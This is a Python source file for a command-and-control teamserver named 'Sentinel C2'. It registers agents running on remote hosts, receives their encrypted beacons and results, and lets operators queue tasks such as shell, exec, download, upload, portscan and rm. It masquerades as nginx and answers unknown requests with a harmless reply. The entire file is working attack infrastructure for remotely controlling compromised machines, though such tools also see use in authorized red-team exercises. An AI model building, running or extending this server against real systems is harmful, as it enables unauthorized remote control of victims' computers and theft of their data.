import argparse
import json
import logging
import os
import signal
import ssl
import sys
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from socketserver import ThreadingMixIn
from typing import Any, Dict, Optional, Tuple
from urllib.parse import parse_qs, urlparse

from . import config, crypto, db

LOG = logging.getLogger("c2")


def setup_logging(log_path: str) -> None:
    os.makedirs(os.path.dirname(log_path), exist_ok=True)
    fmt = logging.Formatter("%(asctime)s %(levelname)s %(name)s %(message)s")
    sh = logging.StreamHandler(sys.stdout)
    sh.setFormatter(fmt)
    fh = logging.FileHandler(log_path)
    fh.setFormatter(fmt)
    LOG.setLevel(logging.INFO)
    LOG.addHandler(sh)
    LOG.addHandler(fh)


def ensure_secrets(conn) -> Tuple[str, str]:
    master = db.meta_get(conn, "master_key") or config.MASTER_KEY
    if not master:
        master = crypto.generate_key()
        db.meta_set(conn, "master_key", master)
        LOG.info("Generated new master key (stored in DB).")
    token = db.meta_get(conn, "operator_token") or config.OPERATOR_TOKEN
    if not token:
        token = crypto.generate_token()
        db.meta_set(conn, "operator_token", token)
        LOG.info("Generated new operator token (stored in DB).")
    # ensure admin operator exists
    db.upsert_operator(conn, "admin", token, role="admin")
    return master, token


def ensure_self_signed_cert(cert_path: str, key_path: str) -> None:
    if os.path.exists(cert_path) and os.path.exists(key_path):
        return
    os.makedirs(os.path.dirname(cert_path), exist_ok=True)
    import subprocess

    cmd = [
        "openssl", "req", "-x509", "-newkey", "rsa:2048",
        "-keyout", key_path, "-out", cert_path,
        "-days", "365", "-nodes",
        "-subj", "/CN=c2.local/O=Sentinel/OU=Operations",
    ]
    subprocess.check_call(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    LOG.info("Generated self-signed TLS certificate at %s", cert_path)


class TeamServer:
    def __init__(self, db_path: str):
        self.conn = db.connect(db_path)
        db.init_db(self.conn)
        self.master_key, self.operator_token = ensure_secrets(self.conn)
        self.start_time = time.time()

    def log_audit(self, actor: str, action: str, detail: str = "") -> None:
        db.audit(self.conn, actor, action, detail)
        LOG.info("AUDIT actor=%s action=%s detail=%s", actor, action, detail)


class Handler(BaseHTTPRequestHandler):
    server_version = "nginx"
    sys_version = ""

    @property
    def ts(self) -> TeamServer:
        return self.server.ts  # type: ignore[attr-defined]

    def log_message(self, fmt: str, *args: Any) -> None:
        LOG.info("%s - %s", self.address_string(), fmt % args)

    def _read_json(self) -> Dict[str, Any]:
        length = int(self.headers.get("Content-Length", "0"))
        raw = self.rfile.read(length) if length > 0 else b"{}"
        if not raw:
            return {}
        return json.loads(raw.decode("utf-8"))

    def _send_json(self, status: int, payload: Dict[str, Any]) -> None:
        body = json.dumps(payload).encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Connection", "close")
        self.end_headers()
        self.wfile.write(body)

    def _send_empty(self, status: int = 404) -> None:
        self.send_response(status)
        self.send_header("Content-Length", "0")
        self.send_header("Connection", "close")
        self.end_headers()

    def _bearer_token(self) -> Optional[str]:
        auth = self.headers.get("Authorization", "")
        if auth.lower().startswith("bearer "):
            return auth.split(" ", 1)[1].strip()
        return None

    def _current_operator(self) -> Optional[Dict[str, Any]]:
        token = self._bearer_token()
        if not token:
            return None
        op = db.get_operator_by_token(self.ts.conn, token)
        if op:
            return op
        # legacy single-token fallback
        if crypto.secure_compare(token, self.ts.operator_token):
            return {"name": "admin", "role": "admin"}
        return None

    def _require_operator(self, role: Optional[str] = None) -> bool:
        op = self._current_operator()
        if not op:
            self._send_json(401, {"error": "unauthorized"})
            return False
        if role == "admin" and op.get("role") != "admin":
            self._send_json(403, {"error": "forbidden"})
            return False
        self.operator = op
        return True

    def _op_name(self) -> str:
        return getattr(self, "operator", {}).get("name", "operator")

    def _remote_ip(self) -> str:
        return self.client_address[0]

    # -------- Agent endpoints --------

    def _handle_agent_register(self) -> None:
        try:
            body = self._read_json()
            agent_id = str(body.get("id", "")).strip()
            enc = body.get("data")
            if not agent_id or not enc:
                self._send_json(400, {"error": "missing fields"})
                return
            try:
                info = json.loads(crypto.decrypt_from_agent(self.ts.master_key, agent_id, enc).decode("utf-8"))
            except Exception:
                self._send_json(400, {"error": "bad envelope"})
                return
            db.upsert_agent(self.ts.conn, agent_id, info, self._remote_ip())
            self.ts.log_audit(agent_id, "agent.register", f"host={info.get('hostname')} user={info.get('username')}")
            # respond with config
            resp = {"status": "ok", "sleep": info.get("sleep", config.DEFAULT_SLEEP), "jitter": info.get("jitter", config.DEFAULT_JITTER)}
            blob = crypto.encrypt_for_agent(self.ts.master_key, agent_id, json.dumps(resp).encode("utf-8"))
            self._send_json(200, {"id": agent_id, "data": blob})
        except Exception as e:
            LOG.exception("register error: %s", e)
            self._send_json(500, {"error": "internal"})

    def _handle_agent_beacon(self) -> None:
        try:
            body = self._read_json()
            agent_id = str(body.get("id", "")).strip()
            if not agent_id:
                self._send_json(400, {"error": "missing id"})
                return
            agent = db.get_agent(self.ts.conn, agent_id)
            if not agent:
                self._send_json(404, {"error": "unknown agent"})
                return
            db.touch_agent(self.ts.conn, agent_id, self._remote_ip())
            tasks = db.pop_pending_tasks(self.ts.conn, agent_id)
            resp = {"tasks": tasks, "ts": int(time.time())}
            blob = crypto.encrypt_for_agent(self.ts.master_key, agent_id, json.dumps(resp).encode("utf-8"))
            self._send_json(200, {"id": agent_id, "data": blob})
        except Exception as e:
            LOG.exception("beacon error: %s", e)
            self._send_json(500, {"error": "internal"})

    def _handle_agent_results(self) -> None:
        try:
            body = self._read_json()
            agent_id = str(body.get("id", "")).strip()
            enc = body.get("data")
            if not agent_id or not enc:
                self._send_json(400, {"error": "missing fields"})
                return
            agent = db.get_agent(self.ts.conn, agent_id)
            if not agent:
                self._send_json(404, {"error": "unknown agent"})
                return
            try:
                payload = json.loads(crypto.decrypt_from_agent(self.ts.master_key, agent_id, enc).decode("utf-8"))
            except Exception:
                self._send_json(400, {"error": "bad envelope"})
                return
            results = payload.get("results", [])
            stored = 0
            for r in results:
                task_id = int(r.get("task_id", 0))
                output = str(r.get("output", ""))
                error = str(r.get("error", ""))
                if task_id > 0:
                    db.add_result(self.ts.conn, task_id, agent_id, output, error)
                    stored += 1
            db.touch_agent(self.ts.conn, agent_id, self._remote_ip())
            self._send_json(200, {"status": "ok", "stored": stored})
        except Exception as e:
            LOG.exception("results error: %s", e)
            self._send_json(500, {"error": "internal"})

    # -------- Operator endpoints --------

    def _handle_op_status(self) -> None:
        if not self._require_operator():
            return
        agents = db.list_agents(self.ts.conn)
        active = sum(1 for a in agents if a.get("status") == "active")
        self._send_json(200, {
            "status": "ok",
            "uptime_sec": int(time.time() - self.ts.start_time),
            "agents_total": len(agents),
            "agents_active": active,
            "listener": f"{config.LISTENER_HOST}:{config.LISTENER_PORT}",
        })

    def _handle_op_agents(self) -> None:
        if not self._require_operator():
            return
        agents = db.list_agents(self.ts.conn)
        now = time.time()
        for a in agents:
            last = a.get("last_seen") or 0
            delta = now - last
            # mark stale if missed 3x sleep+jitter window (rough heuristic)
            sleep = int(a.get("sleep") or 5)
            jitter = int(a.get("jitter") or 20)
            window = max(30, sleep * 3 * (1 + jitter / 100.0))
            a["stale"] = delta > window
            a["last_seen_ago_sec"] = int(delta)
        self._send_json(200, {"agents": agents})

    def _handle_op_agent_detail(self, agent_id: str) -> None:
        if not self._require_operator():
            return
        agent = db.get_agent(self.ts.conn, agent_id)
        if not agent:
            self._send_json(404, {"error": "not found"})
            return
        tasks = db.list_tasks(self.ts.conn, agent_id=agent_id, limit=50)
        self._send_json(200, {"agent": agent, "tasks": tasks})

    def _handle_op_task(self) -> None:
        if not self._require_operator():
            return
        body = self._read_json()
        agent_id = str(body.get("agent_id", "")).strip()
        task_type = str(body.get("type", "")).strip()
        payload = body.get("payload") or {}
        if not agent_id or not task_type:
            self._send_json(400, {"error": "agent_id and type required"})
            return
        if not db.get_agent(self.ts.conn, agent_id):
            self._send_json(404, {"error": "unknown agent"})
            return
        allowed = {"shell", "sysinfo", "ps", "pwd", "cd", "ls", "download", "upload", "sleep", "exit", "jitter", "mkdir", "rm", "cat", "env", "whoami", "netstat", "ifconfig", "exec", "portscan", "setenv", "getenv"}
        if task_type not in allowed:
            self._send_json(400, {"error": f"unsupported task type", "allowed": sorted(allowed)})
            return
        op_name = self._op_name()
        task_id = db.add_task(self.ts.conn, agent_id, task_type, payload, operator=op_name)
        self.ts.log_audit(op_name, "task.create", f"agent={agent_id} type={task_type} task_id={task_id}")
        self._send_json(200, {"status": "queued", "task_id": task_id})

    def _handle_op_tasks(self, query: Dict[str, Any]) -> None:
        if not self._require_operator():
            return
        agent_id = query.get("agent_id")
        if isinstance(agent_id, list):
            agent_id = agent_id[0]
        tasks = db.list_tasks(self.ts.conn, agent_id=agent_id)
        self._send_json(200, {"tasks": tasks})

    def _handle_op_results(self, query: Dict[str, Any]) -> None:
        if not self._require_operator():
            return
        task_id = query.get("task_id")
        agent_id = query.get("agent_id")
        if isinstance(task_id, list):
            task_id = task_id[0]
        if isinstance(agent_id, list):
            agent_id = agent_id[0]
        tid = int(task_id) if task_id else None
        results = db.list_results(self.ts.conn, task_id=tid, agent_id=agent_id)
        self._send_json(200, {"results": results})

    def _handle_op_task_result(self, task_id: int) -> None:
        if not self._require_operator():
            return
        task = db.get_task(self.ts.conn, task_id)
        if not task:
            self._send_json(404, {"error": "not found"})
            return
        results = db.list_results(self.ts.conn, task_id=task_id)
        self._send_json(200, {"task": task, "results": results})

    def _handle_op_audit(self, query: Dict[str, Any]) -> None:
        if not self._require_operator():
            return
        limit = 200
        if query.get("limit"):
            try:
                limit = max(1, min(1000, int(query["limit"][0])))
            except Exception:
                pass
        self._send_json(200, {"events": db.list_audit(self.ts.conn, limit=limit)})

    def _handle_op_operators(self) -> None:
        if not self._require_operator(role="admin"):
            return
        self._send_json(200, {"operators": db.list_operators(self.ts.conn)})

    def _handle_op_operator_create(self) -> None:
        if not self._require_operator(role="admin"):
            return
        body = self._read_json()
        name = str(body.get("name", "")).strip()
        role = str(body.get("role", "operator")).strip() or "operator"
        if not name:
            self._send_json(400, {"error": "name required"})
            return
        if role not in ("admin", "operator", "viewer"):
            self._send_json(400, {"error": "invalid role"})
            return
        token = crypto.generate_token()
        db.upsert_operator(self.ts.conn, name, token, role=role)
        self.ts.log_audit(self._op_name(), "operator.create", f"name={name} role={role}")
        self._send_json(200, {"name": name, "role": role, "token": token})

    def _handle_op_agent_note(self, agent_id: str) -> None:
        if not self._require_operator():
            return
        if not db.get_agent(self.ts.conn, agent_id):
            self._send_json(404, {"error": "not found"})
            return
        body = self._read_json()
        note = str(body.get("note", ""))
        db.set_agent_note(self.ts.conn, agent_id, note)
        self.ts.log_audit(self._op_name(), "agent.note", f"agent={agent_id}")
        self._send_json(200, {"status": "ok"})

    def _handle_op_agent_tags(self, agent_id: str) -> None:
        if not self._require_operator():
            return
        if not db.get_agent(self.ts.conn, agent_id):
            self._send_json(404, {"error": "not found"})
            return
        body = self._read_json()
        tags = body.get("tags", "")
        if isinstance(tags, list):
            tags = ",".join(str(t).strip() for t in tags if str(t).strip())
        db.set_agent_tags(self.ts.conn, agent_id, str(tags))
        self.ts.log_audit(self._op_name(), "agent.tags", f"agent={agent_id} tags={tags}")
        self._send_json(200, {"status": "ok", "tags": str(tags)})

    def _handle_op_task_cancel(self, task_id: int) -> None:
        if not self._require_operator():
            return
        ok = db.cancel_task(self.ts.conn, task_id)
        if not ok:
            self._send_json(404, {"error": "not found or not pending"})
            return
        self.ts.log_audit(self._op_name(), "task.cancel", f"task_id={task_id}")
        self._send_json(200, {"status": "cancelled", "task_id": task_id})

    # -------- Routing --------

    def do_POST(self) -> None:
        parsed = urlparse(self.path)
        path = parsed.path.rstrip("/") or "/"
        try:
            if path == "/a/r":
                return self._handle_agent_register()
            if path == "/a/b":
                return self._handle_agent_beacon()
            if path == "/a/x":
                return self._handle_agent_results()
            if path == "/op/task":
                return self._handle_op_task()
            if path == "/op/operators":
                return self._handle_op_operator_create()
            if path.startswith("/op/agents/") and path.endswith("/note"):
                agent_id = path.split("/")[3]
                return self._handle_op_agent_note(agent_id)
            if path.startswith("/op/agents/") and path.endswith("/tags"):
                agent_id = path.split("/")[3]
                return self._handle_op_agent_tags(agent_id)
            if path.startswith("/op/tasks/") and path.endswith("/cancel"):
                try:
                    tid = int(path.split("/")[3])
                except ValueError:
                    return self._send_json(400, {"error": "bad task id"})
                return self._handle_op_task_cancel(tid)
            self._send_json(404, {"error": "not found"})
        except json.JSONDecodeError:
            self._send_json(400, {"error": "invalid json"})
        except Exception as e:
            LOG.exception("handler error: %s", e)
            self._send_json(500, {"error": "internal"})

    def do_GET(self) -> None:
        parsed = urlparse(self.path)
        path = parsed.path.rstrip("/") or "/"
        query = parse_qs(parsed.query)
        try:
            if path == "/op/status":
                return self._handle_op_status()
            if path == "/op/agents":
                return self._handle_op_agents()
            if path.startswith("/op/agents/"):
                agent_id = path.split("/", 3)[3]
                return self._handle_op_agent_detail(agent_id)
            if path == "/op/tasks":
                return self._handle_op_tasks(query)
            if path == "/op/results":
                return self._handle_op_results(query)
            if path == "/op/audit" or path == "/op/events":
                return self._handle_op_audit(query)
            if path == "/op/operators":
                return self._handle_op_operators()
            if path.startswith("/op/tasks/"):
                try:
                    tid = int(path.split("/", 3)[3])
                except ValueError:
                    return self._send_json(400, {"error": "bad task id"})
                return self._handle_op_task_result(tid)
            # benign default response
            self._send_json(200, {"status": "ok"})
        except Exception as e:
            LOG.exception("handler error: %s", e)
            self._send_json(500, {"error": "internal"})


class ReusableHTTPServer(ThreadingHTTPServer):
    allow_reuse_address = True
    daemon_threads = True

    def __init__(self, addr, handler, teamserver: TeamServer):
        super().__init__(addr, handler)
        self.ts = teamserver


def run_server(host: str, port: int, db_path: str, use_ssl: bool = False, cert: str = "", key: str = "") -> None:
    setup_logging(config.LOG_PATH)
    ts = TeamServer(db_path)
    httpd = ReusableHTTPServer((host, port), Handler, ts)
    if use_ssl:
        ensure_self_signed_cert(cert, key)
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.minimum_version = ssl.TLSVersion.TLSv1_2
        ctx.load_cert_chain(certfile=cert, keyfile=key)
        httpd.socket = ctx.wrap_socket(httpd.socket, server_side=True)
    scheme = "https" if use_ssl else "http"
    LOG.info("Teamserver listening on %s://%s:%s", scheme, host, port)
    LOG.info("Operator token: %s", ts.operator_token)
    LOG.info("Master key (hex): %s", ts.master_key)
    LOG.info("DB: %s", db_path)
    # convenience files for local operator use
    base = os.path.dirname(db_path) or "."
    for name, val in ((".operator_token", ts.operator_token), (".master_key", ts.master_key)):
        p = os.path.join(base, name)
        with open(p, "w") as f:
            f.write(val + "\n")
        try:
            os.chmod(p, 0o600)
        except Exception:
            pass

    def _shutdown(signum, frame):
        LOG.info("Signal %s received, shutting down", signum)
        threading.Thread(target=httpd.shutdown, daemon=True).start()

    signal.signal(signal.SIGINT, _shutdown)
    signal.signal(signal.SIGTERM, _shutdown)
    httpd.serve_forever()


def main() -> None:
    parser = argparse.ArgumentParser(description="Sentinel C2 Teamserver")
    parser.add_argument("--host", default=config.LISTENER_HOST)
    parser.add_argument("--port", type=int, default=config.LISTENER_PORT)
    parser.add_argument("--db", default=config.DB_PATH)
    parser.add_argument("--ssl", action="store_true", default=config.LISTENER_SSL)
    parser.add_argument("--cert", default=config.TLS_CERT)
    parser.add_argument("--key", default=config.TLS_KEY)
    args = parser.parse_args()
    run_server(args.host, args.port, args.db, args.ssl, args.cert, args.key)


if __name__ == "__main__":
    main()
